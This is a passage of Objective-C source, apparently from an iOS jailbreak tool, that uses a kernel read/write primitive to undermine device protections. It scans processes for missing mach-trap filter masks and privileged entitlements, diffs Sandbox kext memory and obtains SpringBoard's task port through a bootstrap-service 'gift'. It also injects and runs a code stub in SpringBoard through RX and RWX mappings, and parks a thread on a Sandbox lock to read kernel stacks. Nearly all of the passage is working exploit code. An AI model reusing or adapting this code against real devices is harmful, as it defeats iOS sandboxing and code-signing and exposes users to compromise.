    (void)krw_duo_general_write(va + 0x900, &zero, 8, &err);
    uint64_t args[8] = { va + 0x800, 0, va + 0x900, 0, 0, 0, 0, 0 };
    uint64_t ret = ~0ULL;
    NSError *callErr = nil;
    BOOL ok = krw_duo_general_call_name("sandbox_init", args, &ret,
                                        &callErr);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMOTE sandbox_init ok=%d ret=0x%llx err=%@",
        ok, (unsigned long long)ret,
        callErr.localizedDescription ?: @"none"]);
    uint64_t errPtr = 0;
    if (krw_duo_general_read(va + 0x900, &errPtr, 8, &err) && errPtr) {
        char msg[240] = {0};
        if (krw_duo_general_read(errPtr, msg, sizeof(msg) - 1, &err) &&
            msg[0]) {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPREMOTE sandbox_init errbuf: %s", msg]);
        }
    }
}

/* SpringBoard's per-task mach trap filter mask lives at proc_ro+0x50
 * (task_ro_data.task_filters.mach_trap_filter_mask). bsd_arm64.c calls the
 * Sandbox mach-trap callback only when bit `call_number` is clear. The mask
 * buffer is in the SPTM-protected read-only zone: a write through the
 * physical-aperture alias raised a permission fault and panic, so this is now
 * read-only diagnostics. */
static BOOL EPLogSpringBoardTrapMask(TCKernel *kernel) {
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    if (!sb || !sb.procAddress) {
        TCTweakCoreWatcherLog(@"EPTRAP SpringBoard proc missing");
        return NO;
    }
    uint64_t procRO = 0, rawMask = 0;
    if (!EPRead(kernel, sb.procAddress + 0x18, &procRO, 8)) {
        TCTweakCoreWatcherLog(@"EPTRAP proc_ro unreadable");
        return NO;
    }
    procRO = EPNormalizePointer(procRO);
    if (!EPIsKernelPointer(procRO) ||
        !EPRead(kernel, procRO + 0x50, &rawMask, 8)) {
        TCTweakCoreWatcherLog(@"EPTRAP mach trap mask pointer unreadable");
        return NO;
    }
    uint64_t mask = EPNormalizePointer(rawMask);
    uint8_t bytes[16] = {0};
    BOOL bytesOK = EPIsKernelPointer(mask) &&
        EPRead(kernel, mask, bytes, sizeof(bytes));
    uint64_t q0 = 0, q1 = 0;
    memcpy(&q0, bytes, 8);
    memcpy(&q1, bytes + 8, 8);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTRAP sb=%d proc=0x%llx ro=0x%llx trapMaskRaw=0x%llx norm=0x%llx "
        @"bytesOK=%d q0=0x%016llx q1=0x%016llx bit44=%u bit45=%u bit46=%u "
        @"write=disabled-sptm-ro",
        sb.pid, (unsigned long long)sb.procAddress,
        (unsigned long long)procRO, (unsigned long long)rawMask,
        (unsigned long long)mask, bytesOK, (unsigned long long)q0,
        (unsigned long long)q1, (unsigned)((bytes[5] >> 4) & 1),
        (unsigned)((bytes[5] >> 5) & 1),
        (unsigned)((bytes[5] >> 6) & 1)]);
    return bytesOK && ((bytes[5] & 0x20) != 0);
}

static BOOL EPEntStringWatched(const char *s) {
    static const char *const kWatched[] = {
        "task_for_pid-allow", "com.apple.system-task-ports",
        "com.apple.private.debug_port", "get-task-allow",
        "dynamic-codesigning", "platform-application",
        "run-unsigned-code", "com.apple.private.cs.debugger", NULL
    };
    if (!s || !s[0]) return NO;
    for (int i = 0; kWatched[i]; ++i) {
        if (strstr(s, kWatched[i]) != NULL) return YES;
    }
    return NO;
}

static void EPInspectEntitlements(TCKernel *kernel, uint64_t proc,
                                  NSString *name, int pid, unsigned uid,
                                  BOOL alwaysLog) {
    if (!proc) return;
    uint64_t roRaw = 0, credRaw = 0, labelRaw = 0, amfiRaw = 0, stateRaw = 0;
    if (!EPRead(kernel, proc + 0x18, &roRaw, 8)) return;
    uint64_t ro = EPNormalizePointer(roRaw);
    if (!EPIsKernelPointer(ro) ||
        !EPRead(kernel, ro + 0x30, &credRaw, 8)) return;
    uint64_t cred = EPNormalizePointer(credRaw);
    if (!EPIsKernelPointer(cred) ||
        !EPRead(kernel, cred + 0x78, &labelRaw, 8)) return;
    uint64_t label = EPNormalizePointer(labelRaw);
    if (!EPIsKernelPointer(label) ||
        !EPRead(kernel, label + 0x08, &amfiRaw, 8)) return;
    uint64_t amfi = EPNormalizePointer(amfiRaw);
    if (!EPIsKernelPointer(amfi) ||
        !EPRead(kernel, amfi + 0x10, &stateRaw, 8)) return;
    uint64_t state = EPNormalizePointer(stateRaw);
    if (!EPIsKernelPointer(state)) return;
    uint8_t st[0x100] = {0};
    if (!EPRead(kernel, state, st, sizeof(st))) return;
    unsigned isPlatform = st[0x4a] & 1;
    NSMutableArray<NSString *> *hits = [NSMutableArray array];
    for (int i = 0; i < 32; ++i) {
        uint64_t off = 0x58 + (uint64_t)i * 0x70;
        uint64_t keyRaw = 0;
        if (!EPRead(kernel, state + off, &keyRaw, 8)) break;
        uint64_t key = EPNormalizePointer(keyRaw);
        if (!EPIsKernelPointer(key)) break;
        char ks[160] = {0};
        if (!EPRead(kernel, key, ks, sizeof(ks) - 1)) continue;
        ks[sizeof(ks) - 1] = 0;
        if (EPEntStringWatched(ks)) {
            [hits addObject:[NSString stringWithUTF8String:ks] ?: @""];
        }
    }
    uint64_t pairs[2][2] = {{0x38, 0x40}, {0x30, 0x38}};
    for (int pi = 0; pi < 2 && hits.count == 0; ++pi) {
        uint64_t ds = 0, de = 0;
        memcpy(&ds, st + pairs[pi][0], 8);
        memcpy(&de, st + pairs[pi][1], 8);
        ds = EPNormalizePointer(ds);
        de = EPNormalizePointer(de);
        if (!EPIsKernelPointer(ds) || !EPIsKernelPointer(de) ||
            de <= ds || de - ds > 0x8000 || de - ds < 8) continue;
        size_t len = (size_t)(de - ds);
        uint8_t *blob = malloc(len + 1);
        if (!blob) break;
        if (!EPRead(kernel, ds, blob, len)) {
            free(blob);
            continue;
        }
        blob[len] = 0;
        size_t start = 0;
        for (size_t j = 0; j <= len; ++j) {
            unsigned char c = blob[j];
            BOOL printable = (c >= 0x20 && c < 0x7f);
            if (printable) continue;
            if (j > start && j - start >= 4 && j - start < 160) {
                char tmp[161];
                size_t l = j - start;
                memcpy(tmp, blob + start, l);
                tmp[l] = 0;
                if (EPEntStringWatched(tmp)) {
                    [hits addObject:[NSString stringWithUTF8String:tmp] ?: @""];
                }
            }
            start = j + 1;
        }
        free(blob);
    }
    if (hits.count > 0 || alwaysLog) {
        NSMutableString *hs = [NSMutableString string];
        NSMutableSet *seen = [NSMutableSet set];
        for (NSString *h in hits) {
            if ([seen containsObject:h]) continue;
            [seen addObject:h];
            if (hs.length) [hs appendString:@","];
            [hs appendString:h];
        }
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPENT name=%@ pid=%d uid=%u proc=0x%llx platform=%u count=%lu "
            @"ent=%@",
            name, pid, uid, (unsigned long long)proc, isPlatform,
            (unsigned long)seen.count, hs]);
    }
}

/* Scan every process for a mach trap filter mask that either is NULL or has
 * bit 45 (task_for_pid) set. Such a process is not stopped by Protobox's
 * syscall-mach policy for task_for_pid. Read-only over KRW. */
static void EPScanTrapMaskCandidates(TCKernel *kernel) {
    static BOOL didScan = NO;
    if (didScan) return;
    didScan = YES;
    NSArray<TCProcessInfo *> *all = TCProcess.shared.allProcesses;
    unsigned scanned = 0, nullMask = 0, bit45Set = 0, unreadable = 0;
    unsigned logged = 0;
    for (TCProcessInfo *pi in all) {
        if (!pi.procAddress) continue;
        uint64_t roRaw = 0, rawMask = 0;
        if (!EPRead(kernel, pi.procAddress + 0x18, &roRaw, 8)) {
            unreadable++;
            continue;
        }
        uint64_t ro = EPNormalizePointer(roRaw);
        if (!EPIsKernelPointer(ro) ||
            !EPRead(kernel, ro + 0x50, &rawMask, 8)) {
            unreadable++;
            continue;
        }
        scanned++;
        if (!rawMask) {
            nullMask++;
            if (logged < 80) {
                logged++;
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPSCAN cand name=%@ pid=%d uid=%u proc=0x%llx "
                    @"trapMask=NULL",
                    pi.name, pi.pid, (unsigned)pi.uid,
                    (unsigned long long)pi.procAddress]);
            }
            EPInspectEntitlements(kernel, pi.procAddress, pi.name, pi.pid,
                                  (unsigned)pi.uid, NO);
            continue;
        }
        uint64_t mask = EPNormalizePointer(rawMask);
        uint8_t b[16] = {0};
        if (!EPIsKernelPointer(mask) ||
            !EPRead(kernel, mask, b, sizeof(b))) {
            unreadable++;
            continue;
        }
        if (b[5] & 0x20) {
            bit45Set++;
            if (logged < 80) {
                logged++;
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPSCAN cand name=%@ pid=%d uid=%u proc=0x%llx "
                    @"trapMask=0x%llx bit45=1",
                    pi.name, pi.pid, (unsigned)pi.uid,
                    (unsigned long long)pi.procAddress,
                    (unsigned long long)mask]);
            }
            EPInspectEntitlements(kernel, pi.procAddress, pi.name, pi.pid,
                                  (unsigned)pi.uid, NO);
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSCAN done procs=%lu scanned=%u nullMask=%u bit45Set=%u "
        @"unreadable=%u",
        (unsigned long)all.count, scanned, nullMask, bit45Set, unreadable]);
    TCProcessInfo *sbInfo = [TCProcess.shared processNamed:@"SpringBoard"];
    if (sbInfo && sbInfo.procAddress) {
        EPInspectEntitlements(kernel, sbInfo.procAddress, @"SpringBoard",
                              sbInfo.pid, (unsigned)sbInfo.uid, YES);
    }
    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    if (selfInfo && selfInfo.procAddress) {
        EPInspectEntitlements(kernel, selfInfo.procAddress, @"Hvrizxn",
                              selfInfo.pid, (unsigned)selfInfo.uid, YES);
        uint64_t ppRaw = 0, pp = 0;
        if (EPRead(kernel, selfInfo.procAddress + 0x10, &ppRaw, 8)) {
            pp = EPNormalizePointer(ppRaw);
            if (EPIsKernelPointer(pp)) {
                EPInspectEntitlements(kernel, pp, @"launchd(parent)", 1, 0,
                                      YES);
            }
        }
    }
}

/* Snapshot Sandbox kext __DATA/__bss, trigger distinct sandbox denials via
 * local task_for_pid on a few pids, snapshot again and print changed bytes.
 * The duplicate-report cache/lock globals are expected to change here. */
static BOOL EPSandboxDiffProbe(TCKernel *kernel) {
    static BOOL did = NO;
    if (did) return NO;
    did = YES;
    const uint64_t staticBase = 0xfffffe000b854c30ULL;
    const size_t size = 0x1551c;
    const size_t chunk = 0x1000;
    uint64_t base = staticBase + kernel.kernelSlide;
    uint8_t *before = malloc(size);
    uint8_t *after = malloc(size);
    if (!before || !after) {
        free(before);
        free(after);
        return NO;
    }
    memset(before, 0, size);
    memset(after, 0, size);
    BOOL r1 = YES;
    for (size_t off = 0; off < size; off += chunk) {
        size_t n = size - off < chunk ? size - off : chunk;
        if (!EPRead(kernel, base + off, before + off, n)) {
            r1 = NO;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPSBDIFF read1 fail off=0x%zx", off]);
            break;
        }
    }
    extern int task_for_pid(uint32_t, int, uint32_t *);
    int pids[4] = {37, 73, 1, 37};
    for (int i = 0; i < 4; ++i) {
        uint32_t port = 0;
        int ret = task_for_pid(mach_task_self(), pids[i], &port);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPSBDIFF tfp pid=%d ret=0x%x port=%u",
            pids[i], (uint32_t)ret, port]);
    }
    BOOL r2 = YES;
    for (size_t off = 0; off < size; off += chunk) {
        size_t n = size - off < chunk ? size - off : chunk;
        if (!EPRead(kernel, base + off, after + off, n)) {
            r2 = NO;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPSBDIFF read2 fail off=0x%zx", off]);
            break;
        }
    }
    unsigned diffs = 0;
    if (r1 && r2) {
        for (size_t off = 0; off < size; ++off) {
            if (before[off] != after[off]) {
                diffs++;
                if (diffs <= 160) {
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"EPSBDIFF off=0x%05zx va=0x%llx %02x->%02x",
                        off, (unsigned long long)(base + off),
                        before[off], after[off]]);
                }
            }
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSBDIFF done r1=%d r2=%d size=0x%zx diffs=%u",
        r1, r2, size, diffs]);
    free(before);
    free(after);
    return diffs > 0;
}

/* Try to publish a bootstrap Mach service from Hvrizxn so SpringBoard can
 * gift us a send right to its task port through a Mach port descriptor
 * (no task_for_pid / mach trap filter involved). */
typedef int (*TCBootstrapCheckInFn)(mach_port_t, const char *, mach_port_t *);
typedef int (*TCBootstrapRegisterFn)(mach_port_t, const char *, mach_port_t);
static mach_port_t gEPGiftRecvPort = MACH_PORT_NULL;
static char gEPGiftName[64] = "com.hvrizxn.velvet.tfrelay";
static BOOL gEPGiftPrepared = NO;
static BOOL gEPGiftTried = NO;

static BOOL EPTryPrepareGiftPort(void) {
    if (gEPGiftTried) return gEPGiftPrepared;
    gEPGiftTried = YES;
    void *bpSym = dlsym(RTLD_DEFAULT, "bootstrap_port");
    mach_port_t bp = bpSym ? *(mach_port_t *)bpSym : MACH_PORT_NULL;
    TCBootstrapCheckInFn checkIn =
        (TCBootstrapCheckInFn)dlsym(RTLD_DEFAULT, "bootstrap_check_in");
    TCBootstrapRegisterFn registerFn =
        (TCBootstrapRegisterFn)dlsym(RTLD_DEFAULT, "bootstrap_register");
    mach_port_t rcv = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
        MACH_PORT_RIGHT_RECEIVE, &rcv);
    kern_return_t ir = KERN_FAILURE;
    if (kr == KERN_SUCCESS && rcv) {
        ir = mach_port_insert_right(mach_task_self(), rcv, rcv,
            MACH_MSG_TYPE_MAKE_SEND);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPGIFT setup bpSym=%d bp=%u checkIn=%d register=%d alloc=0x%x "
        @"port=%u insert=0x%x name=%s",
        bpSym != NULL, bp, checkIn != NULL, registerFn != NULL, kr, rcv, ir,
        gEPGiftName]);
    if (kr != KERN_SUCCESS || !rcv) return NO;
    gEPGiftRecvPort = rcv;
    if (checkIn && bp) {
        mach_port_t sp = MACH_PORT_NULL;
        kern_return_t cr = checkIn(bp, gEPGiftName, &sp);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPGIFT check_in ret=0x%x sp=%u", cr, sp]);
        if (cr == KERN_SUCCESS) {
            gEPGiftPrepared = YES;
            return YES;
        }
    }
    if (registerFn && bp) {
        kern_return_t rr = registerFn(bp, gEPGiftName, rcv);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPGIFT register ret=0x%x", rr]);
        if (rr == KERN_SUCCESS) {
            gEPGiftPrepared = YES;
            return YES;
        }
    }
    return NO;
}

/* Use the prepared bootstrap service from SpringBoard: look it up, send
 * SpringBoard's mach_task_self port right to Hvrizxn in a Mach message,
 * receive it locally, then call mach_vm_remap(target=SpringBoard,
 * source=Hvrizxn) from Hvrizxn. */
static BOOL EPGiftTryRemap(TCKernel *kernel, uint64_t sbMap, uint64_t mapSize,
                           uint64_t alignedSrc, uint32_t sbTaskPort,
                           uint64_t scratch, uint64_t funcOff,
                           BOOL *attempted, NSString **summary,
                           NSError **error) {
    extern int mach_vm_remap(uint32_t, uint64_t *, uint64_t, uint64_t, int,
                             uint32_t, uint64_t, int, int *, int *, int);
    *attempted = NO;
    if (!gEPGiftPrepared || gEPGiftRecvPort == MACH_PORT_NULL) return NO;
    *attempted = YES;
    NSError *e = nil;
    void *bpSym = dlsym(RTLD_DEFAULT, "bootstrap_port");
    if (!bpSym) {
        TCTweakCoreWatcherLog(@"EPGIFT bootstrap_port symbol missing");
        if (error) *error = EPError(50, @"bootstrap_port missing");
        return NO;
    }
    uint32_t sbBp = 0;
    BOOL bpRead = krw_duo_general_read((uint64_t)(uintptr_t)bpSym, &sbBp, 4,
                                       &e);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPGIFT sb bootstrap_port sym=0x%llx read=%d value=%u",
        (unsigned long long)(uintptr_t)bpSym, bpRead, sbBp]);
    if (!bpRead || !sbBp) {
        if (error) *error = EPError(51, @"SpringBoard bootstrap_port unreadable");
        return NO;
    }
    char nameBuf[64] = {0};
    snprintf(nameBuf, sizeof(nameBuf), "%s", gEPGiftName);
    (void)krw_duo_general_write(scratch + 0x100, nameBuf, sizeof(nameBuf), &e);
    uint32_t zero32 = 0;
    (void)krw_duo_general_write(scratch + 0x140, &zero32, 4, &e);
    uint64_t lookupArgs[8] = {(uint64_t)sbBp, scratch + 0x100,
        scratch + 0x140, 0, 0, 0, 0, 0};
    uint64_t lookupRet = ~0ULL;
    NSError *lkErr = nil;
    EPMsgbuf mbLookup = EPMsgbufSnapshot(kernel);
    BOOL lookupOK = krw_duo_general_call_name("bootstrap_look_up",
        lookupArgs, &lookupRet, &lkErr);
    EPLogMsgbufDelta(kernel, mbLookup, @"EPGIFT_LOOKUP");
    uint32_t servicePort = 0;
    (void)krw_duo_general_read(scratch + 0x140, &servicePort, 4, &e);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPGIFT lookup callOK=%d ret=0x%x servicePort=%u err=%@",
        lookupOK, (uint32_t)lookupRet, servicePort,
        lkErr.localizedDescription ?: @"none"]);
    if (!lookupOK || (uint32_t)lookupRet != 0 || !servicePort) {
        if (error) *error = EPError(52, [NSString stringWithFormat:
            @"bootstrap_look_up failed callOK=%d ret=0x%x port=%u",
            lookupOK, (uint32_t)lookupRet, servicePort]);
        return NO;
    }

    typedef struct {
        mach_msg_header_t header;
        mach_msg_body_t body;
        mach_msg_port_descriptor_t port;
    } TCGiftMessage;
    TCGiftMessage msg;
    memset(&msg, 0, sizeof(msg));
    msg.header.msgh_bits =
        MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
    msg.header.msgh_size = (mach_msg_size_t)sizeof(msg);
    msg.header.msgh_remote_port = servicePort;
    msg.header.msgh_local_port = MACH_PORT_NULL;
    msg.header.msgh_id = 0x48565258;
    msg.body.msgh_descriptor_count = 1;
    msg.port.name = sbTaskPort;
    msg.port.pad1 = 0;
    msg.port.pad2 = 0;
    msg.port.disposition = MACH_MSG_TYPE_COPY_SEND;
    msg.port.type = MACH_MSG_PORT_DESCRIPTOR;
    BOOL msgWrote = krw_duo_general_write(scratch + 0x200, &msg,
                                          sizeof(msg), &e);
    uint64_t msgArgs[8] = {scratch + 0x200, MACH_SEND_MSG,
        (uint64_t)sizeof(msg), 0, 0, 0, 0, 0};
    uint64_t msgRet = ~0ULL;
    NSError *mgErr = nil;
    EPMsgbuf mbSend = EPMsgbufSnapshot(kernel);
    BOOL sendOK = msgWrote && krw_duo_general_call_name("mach_msg",
        msgArgs, &msgRet, &mgErr);
    EPLogMsgbufDelta(kernel, mbSend, @"EPGIFT_SEND");
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPGIFT mach_msg wrote=%d callOK=%d ret=0x%x size=%zu err=%@",
        msgWrote, sendOK, (uint32_t)msgRet, sizeof(msg),
        mgErr.localizedDescription ?: @"none"]);
    if (!sendOK || (uint32_t)msgRet != 0) {
        if (error) *error = EPError(53, [NSString stringWithFormat:
            @"mach_msg gift failed write=%d callOK=%d ret=0x%x",
            msgWrote, sendOK, (uint32_t)msgRet]);
        return NO;
    }

    uint8_t rbuf[0x200];
    memset(rbuf, 0, sizeof(rbuf));
    kern_return_t rkr = mach_msg((mach_msg_header_t *)rbuf,
        MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(rbuf), gEPGiftRecvPort,
        1500, MACH_PORT_NULL);
    uint32_t giftedPort = 0, descCount = 0, descType = 0xffffffffu;
    if (rkr == MACH_MSG_SUCCESS) {
        mach_msg_header_t *rh = (mach_msg_header_t *)rbuf;
        if (rh->msgh_bits & MACH_MSGH_BITS_COMPLEX) {
            mach_msg_body_t *body = (mach_msg_body_t *)(rh + 1);
            descCount = body->msgh_descriptor_count;
            if (descCount >= 1) {
                mach_msg_port_descriptor_t *pd =
                    (mach_msg_port_descriptor_t *)(body + 1);
                descType = pd->type;
                if (pd->type == MACH_MSG_PORT_DESCRIPTOR) {
                    giftedPort = pd->name;
                }
            }
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPGIFT recv kr=0x%x port=%u descCount=%u descType=0x%x",
        rkr, giftedPort, descCount, descType]);
    if (rkr != MACH_MSG_SUCCESS || !giftedPort) {
        if (error) *error = EPError(54, [NSString stringWithFormat:
            @"gift receive failed kr=0x%x port=%u", rkr, giftedPort]);
        return NO;
    }

    uint64_t targetAddr = 0;
    int curProt = VM_PROT_READ | VM_PROT_EXECUTE;
    int maxProt = VM_PROT_READ | VM_PROT_EXECUTE;
    EPMsgbuf mbLocal = EPMsgbufSnapshot(kernel);
    int rr = mach_vm_remap(giftedPort, &targetAddr, mapSize, 0,
        1 /* VM_FLAGS_ANYWHERE */, mach_task_self(), alignedSrc,
        0 /* copy = FALSE */, &curProt, &maxProt, 0 /* VM_INHERIT_NONE */);
    EPLogMsgbufDelta(kernel, mbLocal, @"EPGIFT_REMAP");
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPGIFT remap ret=0x%x addr=0x%llx cur=0x%x max=0x%x",
        (uint32_t)rr, (unsigned long long)targetAddr, curProt, maxProt]);
    if (rr != 0 || !targetAddr) {
        if (error) *error = EPError(55, [NSString stringWithFormat:
            @"gift mach_vm_remap ret=0x%x addr=0x%llx",
            (uint32_t)rr, (unsigned long long)targetAddr]);
        return NO;
    }
    uint64_t entry = 0;
    uint32_t flags = 0, scanned = 0;
    BOOL found = EPFindEntry(kernel, sbMap, targetAddr, &entry, &flags,
                             &scanned);
    if (found) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPGIFT entry=0x%llx scanned=%u %@",
            (unsigned long long)entry, scanned, EPDescribeFlags(flags)]);
    } else {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPGIFT entry lookup failed scanned=%u", scanned]);
    }
    uint32_t prot = (flags & EPFlagProtMask) >> EPFlagProtShift;
    BOOL mappedExec = found && (curProt & VM_PROT_EXECUTE) &&
        (flags & EPFlagCSMAssociated) && (prot & VM_PROT_EXECUTE);
    if (mappedExec) {
        uint64_t fn = targetAddr + funcOff;
        uint64_t markerRet = 0;
        NSError *callErr = nil;
        BOOL callOK = krw_duo_general_call_address(fn, NULL, &markerRet,
                                                   &callErr);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPGIFT marker call fn=0x%llx ok=%d result=0x%llx err=%@",
            (unsigned long long)fn, callOK,
            (unsigned long long)markerRet,
            callErr.localizedDescription ?: @"none"]);
        if (callOK && (uint32_t)markerRet == 0x5151u) {
            if (summary) *summary = [NSString stringWithFormat:
                @"gift remap=0x%llx entry=0x%llx flags=0x%08x marker=0x%llx",
                (unsigned long long)targetAddr, (unsigned long long)entry,
                flags, (unsigned long long)markerRet];
            return YES;
        }
    } else {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPGIFT skip marker mappedExec=%d csm=%u prot=0x%x",
            mappedExec, (flags & EPFlagCSMAssociated) ? 1 : 0, prot]);
    }
    if (error) *error = EPError(56, [NSString stringWithFormat:
        @"gift remap failed addr=0x%llx flags=0x%08x csm=%u prot=0x%x",
        (unsigned long long)targetAddr, flags,
        (flags & EPFlagCSMAssociated) ? 1 : 0, prot]);
    return NO;
}

/* Probe whether SpringBoard itself can turn an anonymous page executable:
 * mmap RW, write mov w0,#0x1337; ret, mprotect RX, call via Duo. Then try a
 * direct RWX mmap. Logs msgbuf deltas to identify AMFI/TXM denials. */
static BOOL EPTryLocalExecInSpringBoard(TCKernel *kernel, uint64_t scratch,
                                        NSString **summary, NSError **error) {
    (void)scratch;
    NSError *e = nil;
    uint64_t mmapArgs[8] = {0, 0x4000, 3 /* RW */, 0x1002 /* PRIVATE|ANON */,
        (uint64_t)-1, 0, 0, 0};
    uint64_t mapAddr = 0;
    BOOL mapOK = krw_duo_general_call_name("mmap", mmapArgs, &mapAddr, &e);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPLOCAL mmap RW ok=%d addr=0x%llx err=%@", mapOK,
        (unsigned long long)mapAddr, e.localizedDescription ?: @"none"]);
    static const uint32_t kStub[2] = {0x528266E0u /* mov w0,#0x1337 */,
                                      0xD65F03C0u /* ret */};
    if (mapOK && mapAddr && mapAddr <= 0x00007fffffffffffULL) {
        BOOL wrote = krw_duo_general_write(mapAddr, kStub, sizeof(kStub), &e);
        uint32_t back[2] = {0};
        BOOL readOK = krw_duo_general_read(mapAddr, back, sizeof(back), &e);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPLOCAL stub wrote=%d readOK=%d back=0x%08x%08x",
            wrote, readOK, back[0], back[1]]);
        EPMsgbuf mbProt = EPMsgbufSnapshot(kernel);
        uint64_t mprotArgs[8] = {mapAddr, 0x4000, 5 /* RX */, 0, 0, 0, 0, 0};
        uint64_t protRet = ~0ULL;
        NSError *pErr = nil;
        BOOL protOK = krw_duo_general_call_name("mprotect", mprotArgs,
                                                &protRet, &pErr);
        EPLogMsgbufDelta(kernel, mbProt, @"EPLOCAL_PROT");
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPLOCAL mprotect RX callOK=%d ret=0x%x err=%@",
            protOK, (uint32_t)protRet, pErr.localizedDescription ?: @"none"]);
        if (protOK && (uint32_t)protRet == 0) {
            uint64_t result = 0;
            NSError *cErr = nil;
            BOOL callOK = krw_duo_general_call_address(mapAddr, NULL,
                                                       &result, &cErr);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPLOCAL mprotect-call ok=%d result=0x%llx err=%@",
                callOK, (unsigned long long)result,
                cErr.localizedDescription ?: @"none"]);
            if (callOK && (uint32_t)result == 0x1337u) {
                if (summary) *summary = [NSString stringWithFormat:
                    @"local-SB-exec mmap=0x%llx mprotect=0x%x marker=0x%llx",
                    (unsigned long long)mapAddr, (uint32_t)protRet,
                    (unsigned long long)result];
                return YES;
            }
        }
    }
    uint64_t rwxArgs[8] = {0, 0x4000, 7 /* RWX */, 0x1002, (uint64_t)-1,
        0, 0, 0};
    uint64_t rwxAddr = 0;
    EPMsgbuf mbRwx = EPMsgbufSnapshot(kernel);
    NSError *rErr = nil;
    BOOL rwxOK = krw_duo_general_call_name("mmap", rwxArgs, &rwxAddr, &rErr);
    EPLogMsgbufDelta(kernel, mbRwx, @"EPLOCAL_RWX");
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPLOCAL mmap RWX ok=%d addr=0x%llx err=%@",
        rwxOK, (unsigned long long)rwxAddr,
        rErr.localizedDescription ?: @"none"]);
    if (rwxOK && rwxAddr && rwxAddr <= 0x00007fffffffffffULL) {
        BOOL w2 = krw_duo_general_write(rwxAddr, kStub, sizeof(kStub), &e);
        uint64_t result = 0;
        NSError *cErr = nil;
        BOOL callOK = w2 && krw_duo_general_call_address(rwxAddr, NULL,
                                                         &result, &cErr);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPLOCAL RWX-call wrote=%d ok=%d result=0x%llx err=%@",
            w2, callOK, (unsigned long long)result,
            cErr.localizedDescription ?: @"none"]);
        if (callOK && (uint32_t)result == 0x1337u) {
            if (summary) *summary = [NSString stringWithFormat:
                @"local-SB-exec RWX mmap=0x%llx marker=0x%llx",
                (unsigned long long)rwxAddr, (unsigned long long)result];
            return YES;
        }
    }
    if (error) *error = EPError(58, @"SpringBoard local exec denied");
    return NO;
}

/* Hold Sandbox's duplicate-report rwlock while SpringBoard runs
 * task_for_pid; the target thread blocks inside sb_event (0xa879898 + slide)
 * with its kernel stack parked, so a helper thread can read its kernel stack
 * and find which sb_event caller return address is live. Then unlock. */
typedef struct {
    uint64_t targetThread;
    uint64_t lockAddr;
    uint64_t msgAddr;
    uint64_t slide;
    volatile int stop;
} EPSBLockCtx;
static EPSBLockCtx gEPSBLockCtx;
static pthread_t gEPSBLockThread;
static BOOL gEPSBLockThreadStarted = NO;

static void *EPSBLockHelper(void *arg) {
    EPSBLockCtx *ctx = (EPSBLockCtx *)arg;
    TCKernel *kernel = TCKernel.shared;
    uint64_t cands[4] = {
        0xfffffe000a856c48ULL + ctx->slide,
        0xfffffe000a857e90ULL + ctx->slide,
        0xfffffe000a86689cULL + ctx->slide,
        0xfffffe000a86fdf4ULL + ctx->slide
    };
    BOOL patched = NO;
    unsigned attempts = 0;
    uint8_t *buf = malloc(0x4000);
    if (buf) {
        for (int attempt = 0; attempt < 400 && !patched && !ctx->stop;
             ++attempt) {
            attempts++;
            usleep(5000);
            uint64_t ksRaw = 0, kspRaw = 0;
            if (!EPRead(kernel, ctx->targetThread + 0x150, &ksRaw, 8)) continue;
            uint64_t kstack = EPNormalizePointer(ksRaw);
            if (!EPIsKernelPointer(kstack) ||
                !EPRead(kernel, kstack + 0x60, &kspRaw, 8)) continue;
            uint64_t ksp = EPNormalizePointer(kspRaw);
            if (!EPIsKernelPointer(ksp)) continue;
            uint64_t base = ksp & ~0x3fffULL;
            BOOL readOK = YES;
            for (size_t off = 0; off < 0x4000; off += 0x1000) {
                if (!EPRead(kernel, base + off, buf + off, 0x1000)) {
                    readOK = NO;
                    break;
                }
            }
            if (!readOK) continue;
            const uint64_t *words = (const uint64_t *)buf;
            uint64_t slot = 0;
            uint64_t lrRaw = 0;
            int which = -1;
            for (size_t i = 0; i < 0x4000 / 8; ++i) {
                uint64_t vRaw = words[i];
                uint64_t v = EPNormalizePointer(vRaw);
                int jhit = -1;
                for (int j = 0; j < 4; ++j) {
                    if (v == EPNormalizePointer(cands[j])) {
                        jhit = j;
                        break;
                    }
                }
                if (jhit < 0) continue;
                uint64_t s = base + (uint64_t)i * 8;
                if (s <= ksp || s - ksp >= 0x3000) continue;
                slot = s;
                lrRaw = vRaw;
                which = jhit;
                break;
            }
            if (!slot) continue;
